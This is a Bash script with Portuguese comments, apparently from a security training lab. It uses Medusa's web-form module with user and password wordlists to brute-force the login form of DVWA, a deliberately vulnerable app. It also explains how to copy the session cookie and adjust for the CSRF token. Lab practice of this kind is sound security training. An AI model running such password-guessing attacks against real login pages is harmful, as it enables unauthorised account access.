#!/bin/bash
# ============================================================
# 02_dvwa_web_bruteforce.sh
# Automacao de tentativas de login no formulario web do DVWA
# (Damn Vulnerable Web Application) usando o modulo web-form
# do Medusa.
#
# IMPORTANTE:
#   O modulo web-form do Medusa exige que voce descubra antes,
#   manualmente (inspecionando o HTML/requisicao do navegador),
#   os nomes exatos dos campos do formulario e a mensagem que
#   aparece quando o login falha. Os valores abaixo sao os
#   padroes conhecidos do DVWA, mas confirme no seu ambiente.
#
# PRE-REQUISITOS:
#   - DVWA instalado e acessivel (ex: http://192.168.56.103/dvwa)
#   - Nivel de seguranca do DVWA definido como "low" para o teste
#   - Cookie de sessao PHPSESSID valido (copiado do navegador)
#
# USO:
#   chmod +x 02_dvwa_web_bruteforce.sh
#   ./02_dvwa_web_bruteforce.sh <IP_DO_ALVO> <PHPSESSID>
# ============================================================

set -euo pipefail

ALVO="${1:-}"
SESSAO="${2:-}"
WORDLIST_USUARIOS="../wordlists/usuarios.txt"
WORDLIST_SENHAS="../wordlists/senhas.txt"

if [ -z "$ALVO" ] || [ -z "$SESSAO" ]; then
  echo "Uso: $0 <IP_DO_ALVO> <PHPSESSID>"
  echo "Exemplo: $0 192.168.56.103 ab12cd34ef56gh78"
  echo ""
  echo "Como obter o PHPSESSID:"
  echo "  1. Abra o DVWA no navegador e faca login uma vez manualmente."
  echo "  2. Abra as ferramentas de desenvolvedor (F12) > Aba 'Armazenamento/Cookies'."
  echo "  3. Copie o valor do cookie 'PHPSESSID'."
  exit 1
fi

echo "Iniciando automacao de tentativas no formulario de login do DVWA ..."
echo "Alvo: $ALVO"
echo ""

medusa -h "$ALVO" \
       -U "$WORDLIST_USUARIOS" \
       -P "$WORDLIST_SENHAS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -T 1 \
       -t 4

echo ""
echo "Observacao: muitos ambientes DVWA exigem o token CSRF 'user_token'"
echo "no corpo do POST. Nesse caso, ajuste FORM-DATA para incluir o campo"
echo "'user_token=', e use a flag -m COOKIE:\"PHPSESSID=$SESSAO\" do Medusa"
echo "para manter a sessao autenticada durante as tentativas."
